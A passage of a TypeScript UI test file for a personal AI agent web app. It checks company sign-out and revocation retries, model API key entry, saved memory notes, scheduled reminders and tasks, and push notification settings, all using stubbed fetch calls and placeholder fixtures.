    fireEvent.click(within(screen.getByRole("table")).getByRole("button", { name: "Acme" }));
    expect(window.location.search).toBe(`?company=${encodeURIComponent("https://auth.acme.example")}`);
    expect(screen.getByRole("heading", { level: 1, name: "Acme" })).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "End conversation" }));
    fireEvent.click(screen.getByRole("button", { name: "Sign out of Acme" }));
    expect(sent).toEqual([
      { type: "poppy.direct.close", conversationId: "c1" },
      { type: "poppy.signout", issuer: toIssuer("https://auth.acme.example"), account: "a***@example.com" }
    ]);
  });

  it("lists a sign-out the Company hasn't accepted, says the access is still live, and tries again", () => {
    const issuer = toIssuer("https://auth.globex.example");
    const expiresAt = Date.UTC(2026, 10, 12, 9, 30);
    const signOuts = [
      { id: "so_1", issuer, company: "Globex", account: "g***@example.com", reason: "sign_out" as const, error: "invalid_client", attempts: 2, expiresAt, nextAt: Date.now() + 10 * 60_000 },
      { id: "so_2", issuer, company: "Globex", account: "work", reason: "sign_out" as const, error: "invalid_client", attempts: 5, expiresAt: null, nextAt: null }
    ];
    const { sent } = open("/companies", session({}, { accounts, signOuts }));
    // In the table: no account there, but not simply signed out either.
    const table = screen.getByRole("table");
    expect(within(table).getByText("Sign-out not accepted yet")).toBeTruthy();
    fireEvent.click(within(table).getByRole("button", { name: "Globex" }));
    // Its page: what happened, the code, the tries, until when access stays live, and what the agent does next.
    const list = screen.getByRole("list", { name: "Sign-outs not accepted by Globex" });
    const [first, second] = within(list).getAllByRole("listitem");
    expect(within(first!).getByText("Sign-out not accepted by Globex yet (invalid_client)")).toBeTruthy();
    expect(first!.textContent).toContain("Your agent no longer uses this account, but the access Globex granted stays live there until");
    expect(first!.querySelector("time")!.getAttribute("dateTime")).toBe(new Date(expiresAt).toISOString());
    expect(first!.textContent).toContain(", unless you revoke it at Globex.");
    expect(first!.textContent).toContain("Tried 2 times · Trying again at");
    expect(second!.textContent).toContain("stays live there until you revoke it at Globex.");
    expect(second!.textContent).toContain("Tried 5 times · Your agent has stopped trying");
    // No empty "Not signed in" state while access is still live.
    expect(screen.queryByText("Not signed in")).toBeNull();
    // Try again names the sign-out, not the account, so it never signs out of an account signed in again since.
    fireEvent.click(within(second!).getByRole("button", { name: "Try again" }));
    expect(sent).toEqual([{ type: "poppy.revoke.retry", id: "so_2" }]);
  });

  it("lists access a step-up replaced that the Company hasn't revoked, apart from sign-outs, beside the account still signed in", () => {
    const issuer = toIssuer("https://auth.acme.example");
    const expiresAt = Date.UTC(2026, 10, 12, 9, 30);
    const signOuts = [{ id: "so_9", issuer, company: "Acme", account: "a***@example.com", reason: "step_up" as const, error: "invalid_client", attempts: 1, expiresAt, nextAt: Date.now() + 60_000 }];
    const { sent } = open("/companies", session({}, { accounts, signOuts }));
    const table = screen.getByRole("table");
    // Still signed in: the table shows the account, not a sign-out.
    expect(within(table).getByText("a***@example.com")).toBeTruthy();
    expect(within(table).queryByText("Sign-out not accepted yet")).toBeNull();
    fireEvent.click(within(table).getByRole("button", { name: "Acme" }));
    expect(screen.getByRole("button", { name: "Sign out of Acme" })).toBeTruthy();
    expect(screen.queryByRole("list", { name: "Sign-outs not accepted by Acme" })).toBeNull();
    const [item] = within(screen.getByRole("list", { name: "Replaced access not revoked by Acme" })).getAllByRole("listitem");
    expect(within(item!).getByText("Revoking replaced access not accepted by Acme yet (invalid_client)")).toBeTruthy();
    expect(item!.textContent).toContain("You gave your agent more access to this account, and it uses only the new access, but the access it had before stays live there until");
    expect(item!.textContent).toContain(", unless you revoke it at Acme.");
    fireEvent.click(within(item!).getByRole("button", { name: "Try again" }));
    expect(sent).toEqual([{ type: "poppy.revoke.retry", id: "so_9" }]);
  });

  it("says what will appear when there are no Companies", () => {
    open("/companies");
    expect(screen.getByText("No Companies yet")).toBeTruthy();
  });
});

describe("settings page", () => {
  it("shows the account, the model and the agent's public identity", async () => {
    open("/settings");
    expect(screen.getByText(/Signed in as/).textContent).toBe("Signed in as ada@example.com with Google.");
    expect(screen.getByRole("button", { name: "Sign out of this agent" })).toBeTruthy();
    expect(await screen.findByText("anthropic/claude-sonnet-5-5")).toBeTruthy();
    expect(screen.getByText(/Using the demo \(Claude Sonnet 5.5\)/)).toBeTruthy();
    expect(await screen.findByText("https://agent.example/poppy/client.json")).toBeTruthy();
    expect(screen.getByText("Example Personal Agent")).toBeTruthy();
    // The key is a password field; the only visible text field is the Anthropic workspace ID, which isn't a secret.
    expect(screen.getAllByRole("textbox").map((field) => field.getAttribute("placeholder"))).toEqual(["wrkspc_…"]);
  });

  it("says where the identity lives when this address doesn't serve it", async () => {
    vi.stubGlobal("fetch", vi.fn(async () => new Response("Not found", { status: 404 })));
    open("/settings");
    expect(await screen.findByText(/served only at the agent's public address/)).toBeTruthy();
  });

  it("switches the theme and remembers it", () => {
    // Node's own (disabled) localStorage hides happy-dom's, so give the page one.
    const store = new Map<string, string>();
    vi.stubGlobal("localStorage", {
      getItem: (key: string) => store.get(key) ?? null,
      setItem: (key: string, value: string) => void store.set(key, value),
      removeItem: (key: string) => void store.delete(key)
    });
    open("/settings");
    fireEvent.click(screen.getByRole("radio", { name: "Dark" }));
    expect(document.documentElement.getAttribute("data-mode")).toBe("dark");
    expect(localStorage.getItem("theme")).toBe("dark");
    fireEvent.click(screen.getByRole("radio", { name: "Match this device" }));
    expect(localStorage.getItem("theme")).toBeNull();
  });
});

describe("model settings", () => {
  const NO_KEY: Entitlement = { lane: "none", reason: "no_key", key: null, demo: null, model: null };
  const OWN_KEY: Entitlement = {
    lane: "own_key",
    reason: null,
    key: { provider: "anthropic", status: "valid", source: "pasted", addedAt: Date.UTC(2026, 9, 11), workspace: null },
    demo: null,
    model: { provider: "anthropic", id: "claude-sonnet-5-5", name: "Claude Sonnet 5.5" }
  };

  it("shows today's demo spend as a meter, and the deployment's operator's access to keys", async () => {
    open("/settings");
    const meter = await screen.findByRole("meter", { name: "Demo allowance used today" });
    expect(meter.getAttribute("aria-valuenow")).toBe("0.5");
    expect(meter.getAttribute("aria-valuemax")).toBe("2");
    expect(screen.getByText("$0.50 of $2.00 used today")).toBeTruthy();
    expect(screen.getByText(/Whoever runs this deployment could read it/)).toBeTruthy();
    expect(screen.getByText(/set a spending limit on the key with your provider/)).toBeTruthy();
  });

  it("offers a pasted Anthropic, OpenAI or Gemini key, and nothing else", async () => {
    stubFetch(NO_KEY);
    const { container } = open("/settings");
    const keyInput = (await screen.findByLabelText("API key")) as HTMLInputElement;
    const providers = screen.getAllByRole("radio").filter((radio) => radio.getAttribute("name") === "model-key-provider");
    expect(providers.map((radio) => radio.getAttribute("value"))).toEqual(["anthropic", "openai", "google"]);
    expect(screen.queryByLabelText(/Workspace ID/)).toBeTruthy();

    const geminiRadio = providers.find((radio) => radio.getAttribute("value") === "google")!;
    fireEvent.click(geminiRadio);
    expect(screen.queryByLabelText(/Workspace ID/)).toBeNull();
    expect(keyInput.placeholder).toBe("AQ.…");

    expect(container.querySelector('a[href^="/auth/"]')).toBeNull();
    expect(container.textContent).not.toMatch(/openrouter/i);
  });

  it("says plainly when the agent needs a key, on every place, and leads to Settings", async () => {
    stubFetch(NO_KEY);
    open("/");
    expect((await screen.findByText("Your agent needs a model key before it can answer.")).closest("[role=status]")).toBeTruthy();
    fireEvent.click(screen.getByRole("link", { name: "Add a key in Settings" }));
    expect(window.location.pathname).toBe("/settings");
    expect(await screen.findByText("Needs a key: your agent can't call a model until you add one.")).toBeTruthy();
    expect(screen.getByText("None until your agent has a key or the demo")).toBeTruthy();
  });

  it("says a personal account's shared demo allowance ran out, never naming an organisation", async () => {
    const capped: Entitlement = { ...DEMO, lane: "none", reason: "domain_cap", model: null, demo: { ...DEMO.demo!, domainCapped: true, domain: null } };
    stubFetch(capped);
    open("/settings");
    const banner = (await screen.findByText(/^Today's shared demo allowance for personal accounts is used up\./)).closest("[role=status]");
    expect(banner?.textContent).toContain("Today's shared demo allowance for personal accounts is used up. Your agent resumes at midnight UTC, or with your own key.");
    expect(banner?.textContent).not.toMatch(/organisation/i);
    const meter = screen.getByText(/Resets at midnight UTC\. Today's shared demo allowance for personal accounts is used up\./);
    expect(meter.textContent).not.toMatch(/organisation/i);
  });

  it("says a Workspace domain's demo allowance ran out, naming the domain", async () => {
    const capped: Entitlement = { ...DEMO, lane: "none", reason: "domain_cap", model: null, demo: { ...DEMO.demo!, domainCapped: true, domain: "acme.example" } };
    stubFetch(capped);
    open("/");
    const banner = (await screen.findByText(/^Your organisation \(acme\.example\) has used today's demo allowance\./)).closest("[role=status]");
    expect(banner?.textContent).toContain("Your organisation (acme.example) has used today's demo allowance. Your agent resumes at midnight UTC, or with your own key.");
    expect(banner?.textContent).not.toMatch(/personal accounts/);
  });

  it("says a refused key stopped the agent, with no demo fallback", async () => {
    stubFetch({ ...OWN_KEY, lane: "none", reason: "key_invalid", key: { ...OWN_KEY.key!, status: "invalid" }, model: null });
    open("/settings");
    expect(await screen.findByText(/Anthropic refused your key, so your agent has stopped calling the model. It won't fall back to the demo./)).toBeTruthy();
  });

  it("sends a pasted key once, then shows only its provider", async () => {
    const posted: Array<{ method: string; body: unknown }> = [];
    const key = "sk-ant-test-good-0123456789abcdef";
    vi.stubGlobal(
      "fetch",
      vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
        if (String(input) === "/api/entitlement") return Response.json(NO_KEY);
        if (String(input) === "/api/model-key") {
          posted.push({ method: init?.method ?? "GET", body: init?.body ? JSON.parse(String(init.body)) : null });
          return init?.method === "DELETE" ? Response.json(NO_KEY) : Response.json(OWN_KEY);
        }
        return new Response("Not found", { status: 404 });
      })
    );
    const { container } = open("/settings");
    const input = (await screen.findByLabelText("API key")) as HTMLInputElement;
    expect(input.type).toBe("password");
    fireEvent.change(input, { target: { value: key } });
    fireEvent.click(screen.getByRole("button", { name: "Check and save key" }));
    expect(await screen.findByText(/Using your/)).toBeTruthy();
    expect(screen.getByText(/Using your/).textContent).toContain("Anthropic key for Claude Sonnet 5.5");
    expect(posted).toEqual([{ method: "POST", body: { provider: "anthropic", key } }]);
    expect(input.value).toBe("");
    expect(container.innerHTML).not.toContain(key);

    fireEvent.click(screen.getByRole("button", { name: "Remove key" }));
    expect(await screen.findByText("Needs a key: your agent can't call a model until you add one.")).toBeTruthy();
    expect(posted.at(-1)).toEqual({ method: "DELETE", body: null });
  });

  it("offers a workspace ID for Anthropic keys only, and sends it only when given", async () => {
    const posted: unknown[] = [];
    vi.stubGlobal(
      "fetch",
      vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
        if (String(input) === "/api/entitlement") return Response.json(NO_KEY);
        if (String(input) === "/api/model-key") {
          posted.push(JSON.parse(String(init?.body)));
          return Response.json({ ...OWN_KEY, key: { ...OWN_KEY.key!, workspace: "wrkspc_01Test" } });
        }
        return new Response("Not found", { status: 404 });
      })
    );
    open("/settings");
    const key = (await screen.findByLabelText("API key")) as HTMLInputElement;
    const workspace = screen.getByLabelText(/Workspace ID/) as HTMLInputElement;
    expect(workspace.type).toBe("text");
    fireEvent.click(screen.getByRole("radio", { name: "OpenAI" }));
    expect(screen.queryByLabelText(/Workspace ID/)).toBeNull();
    fireEvent.click(screen.getByRole("radio", { name: "Anthropic" }));
    fireEvent.change(key, { target: { value: "sk-ant-test-unscoped-0123456789" } });
    fireEvent.change(screen.getByLabelText(/Workspace ID/), { target: { value: " wrkspc_01Test " } });
    fireEvent.click(screen.getByRole("button", { name: "Check and save key" }));
    expect(await screen.findByText(/Using your/)).toBeTruthy();
    expect(screen.getByText(/Using your/).textContent).toContain("in workspace wrkspc_01Test");
    expect(posted).toEqual([{ provider: "anthropic", key: "sk-ant-test-unscoped-0123456789", workspace: "wrkspc_01Test" }]);
  });

  it("shows the agent's refusal of a key, and keeps what was typed", async () => {
    vi.stubGlobal(
      "fetch",
      vi.fn(async (input: RequestInfo | URL) =>
        String(input) === "/api/entitlement"
          ? Response.json(NO_KEY)
          : String(input) === "/api/model-key"
            ? Response.json({ error: "Anthropic refused that key." }, { status: 400 })
            : new Response("Not found", { status: 404 })
      )
    );
    open("/settings");
    const input = (await screen.findByLabelText("API key")) as HTMLInputElement;
    fireEvent.change(input, { target: { value: "sk-ant-test-bad-0123456789" } });
    fireEvent.click(screen.getByRole("button", { name: "Check and save key" }));
    expect((await screen.findByRole("alert")).textContent).toBe("Anthropic refused that key.");
    expect(input.getAttribute("aria-invalid")).toBe("true");
  });
});

describe("memory settings", () => {
  const NOTES = [
    { id: 2, text: "Prefers trains to planes", source: "agent", createdAt: Date.UTC(2026, 9, 11) },
    { id: 1, text: "Vegetarian", source: "user", createdAt: Date.UTC(2026, 9, 10) }
  ];

  /** `/api/memories` answering `notes`, recording each call; deleting removes notes as the agent would. */
  function stubMemories(notes = NOTES) {
    let held = [...notes];
    const calls: string[] = [];
    vi.stubGlobal(
      "fetch",
      vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
        const url = String(input);
        if (url === "/api/entitlement") return Response.json(DEMO);
        if (!url.startsWith("/api/memories")) return new Response("Not found", { status: 404 });
        const method = init?.method ?? "GET";
        calls.push(`${method} ${url}`);
        if (method === "GET") return Response.json({ memories: held, limit: 200 });
        if (url === "/api/memories") {
          const forgotten = held.length;
          held = [];
          return Response.json({ forgotten });
        }
        held = held.filter((note) => `/api/memories/${note.id}` !== url);
        return new Response(null, { status: 204 });
      })
    );
    return calls;
  }

  it("lists each note with whose it is, and deletes one with its own button", async () => {
    const calls = stubMemories();
    open("/settings");
    const list = await screen.findByRole("list", { name: "Your agent's notes" });
    expect(within(list).getAllByRole("listitem").map((item) => item.textContent)).toEqual([
      expect.stringMatching(/^Prefers trains to planesYour agent noted, /),
      expect.stringMatching(/^VegetarianYou said, /)
    ]);
    expect(screen.getByText(/2 of 200 notes\. Deleting notes does not delete your conversation/)).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Delete note: Vegetarian" }));
    await waitFor(() => expect(screen.queryByText("Vegetarian")).toBeNull());
    expect(calls).toEqual(["GET /api/memories", "DELETE /api/memories/1", "GET /api/memories"]);
  });

  it("forgets everything only after a second click, and can be cancelled", async () => {
    const calls = stubMemories();
    open("/settings");
    await screen.findByRole("list", { name: "Your agent's notes" });
    fireEvent.click(screen.getByRole("button", { name: "Delete all saved notes" }));
    fireEvent.click(screen.getByRole("button", { name: "Keep them" }));
    expect(calls).toEqual(["GET /api/memories"]);
    fireEvent.click(screen.getByRole("button", { name: "Delete all saved notes" }));
    fireEvent.click(screen.getByRole("button", { name: "Delete all 2 notes" }));
    expect(await screen.findByText(/No notes yet/)).toBeTruthy();
    expect(calls).toEqual(["GET /api/memories", "DELETE /api/memories", "GET /api/memories"]);
  });
});

describe("scheduled settings", () => {
  const ITEMS: ScheduledItem[] = [
    {
      id: "sch_aaaaaaaaaa",
      kind: "reminder",
      text: "Call the bank",
      nextRun: Date.UTC(2026, 9, 12, 16, 0),
      repeats: "once",
      timeZone: "Europe/London",
      status: "active",
      failures: 0,
      lastRun: null,
      lastOutcome: null
    },
    {
      id: "sch_bbbbbbbbbb",
      kind: "task",
      text: "Check whether my print order has shipped",
      nextRun: Date.UTC(2026, 9, 13, 8, 0),
      repeats: "every weekday at 09:00",
      timeZone: "Europe/London",
      status: "paused",
      failures: 3,
      lastRun: Date.UTC(2026, 9, 12, 8, 0),
      lastOutcome: "failed"
    },
    {
      id: "sch_cccccccccc",
      kind: "reminder",
      text: "Bins out",
      nextRun: Date.UTC(2026, 9, 18, 19, 0),
      repeats: "every Sunday at 20:00",
      timeZone: "Europe/London",
      status: "paused",
      failures: 0,
      lastRun: null,
      lastOutcome: null,
      pausedReason: "this account can no longer sign in"
    }
  ];

  /** `/api/schedules` answering `items`, recording each call; cancelling removes one as the agent would. */
  function stubSchedules(items: readonly ScheduledItem[] = ITEMS) {
    let held = [...items];
    const calls: string[] = [];
    vi.stubGlobal(
      "fetch",
      vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
        const url = String(input);
        if (url === "/api/entitlement") return Response.json(DEMO);
        if (!url.startsWith("/api/schedules")) return new Response("Not found", { status: 404 });
        const method = init?.method ?? "GET";
        calls.push(`${method} ${url}`);
        if (method === "GET") return Response.json({ schedules: held, limit: 20 });
        held = held.filter((item) => `/api/schedules/${item.id}` !== url);
        return new Response(null, { status: 204 });
      })
    );
    return calls;
  }

  it("lists each reminder and task with what, when next, how it repeats and its status, and cancels one with its own button", async () => {
    const calls = stubSchedules();
    open("/settings");
    const list = await screen.findByRole("list", { name: "Your reminders and tasks" });
    const items = within(list).getAllByRole("listitem").map((item) => item.textContent);
    // In the item's own zone, in the browser's own locale: 17:00 or 05:00 PM (CI's default locale is en-US).
    expect(items[0]).toMatch(/^ReminderCall the bankOnce · next .*(17:00|05:00\s?PM).* \(Europe\/London\)Cancel$/);
    expect(items[1]).toBe("TaskCheck whether my print order has shippedPaused after 3 failed runs in a rowCancel");
    expect(items[2]).toBe("ReminderBins outPaused: this account can no longer sign inCancel");
    expect(screen.getByText(/1 of 20 waiting/)).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Cancel reminder: Call the bank" }));
    await waitFor(() => expect(screen.queryByText("Call the bank")).toBeNull());
    expect(calls).toEqual(["GET /api/schedules", "DELETE /api/schedules/sch_aaaaaaaaaa", "GET /api/schedules"]);
  });

  it("says when a reminder couldn't be shown: a retry waiting, a one-off that failed with Dismiss, a repeat's missed one", async () => {
    const base = { kind: "reminder", timeZone: "UTC", failures: 0, lastRun: null } as const;
    const calls = stubSchedules([
      { ...base, id: "sch_dddddddddd", text: "Call the bank", nextRun: Date.UTC(2026, 9, 12, 16, 1), repeats: "once", status: "active", lastOutcome: "retrying", attempts: 1, retryDue: Date.UTC(2026, 9, 12, 16, 0) },
      { ...base, id: "sch_eeeeeeeeee", text: "Stretch", nextRun: Date.UTC(2026, 9, 13, 9, 0), repeats: "every day at 09:00", status: "active", lastOutcome: "failed", attempts: 0, retryDue: null },
      { ...base, id: "sch_ffffffffff", text: "Post the letter", nextRun: null, repeats: "once", status: "failed", lastOutcome: "failed", attempts: 4, retryDue: null }
    ]);
    open("/settings");
    const list = await screen.findByRole("list", { name: "Your reminders and tasks" });
    const items = within(list).getAllByRole("listitem").map((item) => item.textContent);
    expect(items[0]).toMatch(/^ReminderCall the bankCouldn't be shown at .*(16:00|04:00\s?PM).*; trying again at .*(16:01|04:01\s?PM).* \(UTC\)Cancel$/);
    expect(items[1]).toMatch(/^ReminderStretchEvery day at 09:00 · next .* \(UTC\) · the last one couldn't be shownCancel$/);
    expect(items[2]).toBe("ReminderPost the letterDidn't reach you: it couldn't be shown after 4 triesDismiss");
    fireEvent.click(screen.getByRole("button", { name: "Dismiss reminder: Post the letter" }));
    await waitFor(() => expect(screen.queryByText("Post the letter")).toBeNull());
    expect(calls).toContain("DELETE /api/schedules/sch_ffffffffff");
  });

  it("says how to ask for one when nothing is scheduled", async () => {
    stubSchedules([]);
    open("/settings");
    expect(await screen.findByText(/Nothing scheduled\. Ask your agent, for example “Remind me at 5pm to call the bank”/)).toBeTruthy();
  });
});

describe("notification settings", () => {
  let subscribedKey: number[] | null = null;
  const KEY = "BP4z9KsN6nGRTbVYI_c7VJSPQTBtkgcy27mlmlMoZIIgDll6e3vCYLocInmYWAmS6TlzAC8wEqKK6PBru3jl7A8";
  const SUBSCRIPTION = { endpoint: "https://fcm.googleapis.com/fcm/send/device", expirationTime: null, keys: { p256dh: "BCVx", auth: "BTBZ" } };

  /**
   * A browser that can take push messages: its service worker container, push
   * manager and notification permission, recording what the page asks of each.
   */
  function stubBrowser(permissionAfterAsking: NotificationPermission = "granted") {
    const log: string[] = [];
    subscribedKey = null;
    let current: { endpoint: string; toJSON(): unknown; unsubscribe(): Promise<boolean> } | null = null;
    let permission: NotificationPermission = "default";
    const registration = {
      pushManager: {
        getSubscription: async () => current,
        subscribe: async (options: { userVisibleOnly: boolean; applicationServerKey: Uint8Array }) => {
          subscribedKey = Array.from(options.applicationServerKey);
          log.push(`subscribe userVisibleOnly=${options.userVisibleOnly} key=${options.applicationServerKey.length} bytes`);
          current = {
            endpoint: SUBSCRIPTION.endpoint,
            toJSON: () => SUBSCRIPTION,
            unsubscribe: async () => {
              log.push("unsubscribe");
              current = null;
              return true;
            }
          };
          return current;
        }
      }
    };
    Object.defineProperty(window.navigator, "serviceWorker", {
      configurable: true,
      value: {
        getRegistration: async () => registration,
        register: async (url: string, options: { scope: string }) => {
          log.push(`register ${url} scope ${options.scope}`);
          return registration;
        },
        ready: Promise.resolve(registration)
      }
    });
    vi.stubGlobal("PushManager", class {});
    vi.stubGlobal("Notification", {
      get permission() {
        return permission;
      },
      requestPermission: async () => {
        log.push("ask permission");
        permission = permissionAfterAsking;
        return permission;
      }
    });
    return log;
  }

  /** `/api/push/key` answering `key`, and the subscription routes, recording each call and body. */
  function stubPushApi(key: string | null = KEY) {
    const calls: string[] = [];
    vi.stubGlobal(
      "fetch",
      vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
        const url = String(input);
        if (url === "/api/entitlement") return Response.json(DEMO);
        if (url === "/api/push/key") return Response.json({ publicKey: key });
        if (url !== "/api/push/subscription") return new Response("Not found", { status: 404 });
        calls.push(`${init?.method} ${url} ${String(init?.body)}`);
        return new Response(null, { status: init?.method === "POST" ? 201 : 204 });
      })
    );
    return calls;
  }

  afterEach(() => {
    delete (window.navigator as { serviceWorker?: unknown }).serviceWorker;
  });

  it("turns notifications on: asks permission, subscribes with the deployment's key and hands the subscription to the agent; off unsubscribes and forgets it", async () => {
    const log = stubBrowser();
    const calls = stubPushApi();
    open("/settings");
    const toggle = (await screen.findByRole("switch", { name: "Notifications on this device" })) as HTMLInputElement;
    expect(toggle.checked).toBe(false);
    expect(screen.getByText(/Add to Home Screen/)).toBeTruthy();
    expect(calls).toEqual([]);

    fireEvent.click(toggle);
    await waitFor(() => expect(toggle.checked).toBe(true));
    expect(log).toEqual(["ask permission", "register /sw.js scope /", "subscribe userVisibleOnly=true key=65 bytes"]);
    // Decode the fixed fixture independently of src/base64url.ts.
    expect(subscribedKey).toEqual(Array.from(atob(KEY.replace(/-/g, "+").replace(/_/g, "/")), (char) => char.charCodeAt(0)));
    expect(calls).toEqual([`POST /api/push/subscription ${JSON.stringify(SUBSCRIPTION)}`]);

    fireEvent.click(toggle);
    await waitFor(() => expect(toggle.checked).toBe(false));
    expect(calls.at(-1)).toBe(`DELETE /api/push/subscription ${JSON.stringify({ endpoint: SUBSCRIPTION.endpoint })}`);
    expect(log.at(-1)).toBe("unsubscribe");
  });

  it("subscribes nothing when the browser's permission is refused, and says how to allow it", async () => {
    const log = stubBrowser("denied");
    const calls = stubPushApi();
    open("/settings");
    fireEvent.click(await screen.findByRole("switch", { name: "Notifications on this device" }));
    expect((await screen.findByRole("alert")).textContent).toMatch(/^This browser blocks notifications from your agent/);
    expect(log).toEqual(["ask permission"]);
    expect(calls).toEqual([]);
  });

  it("hides the option when the deployment has no VAPID key", async () => {
    stubBrowser();
    stubPushApi(null);
    open("/settings");
    // The key request has answered once the other sections have loaded from theirs; then nothing appeared.
    await screen.findByText(/Your reminders and tasks couldn't be loaded/);
    await new Promise((resolve) => setTimeout(resolve, 20));
    expect(screen.queryByRole("switch", { name: "Notifications on this device" })).toBeNull();
    expect(screen.queryByRole("heading", { name: "Notifications" })).toBeNull();
  });

  it("says how to get them on an iPhone when this browser can't take push messages", async () => {
    stubPushApi();
    open("/settings");
    expect(await screen.findByText(/This browser can't show notifications from your agent\. On iPhone and iPad, notifications reach only the app added to your Home Screen/)).toBeTruthy();
    expect(screen.queryByRole("switch")).toBeNull();
  });
});
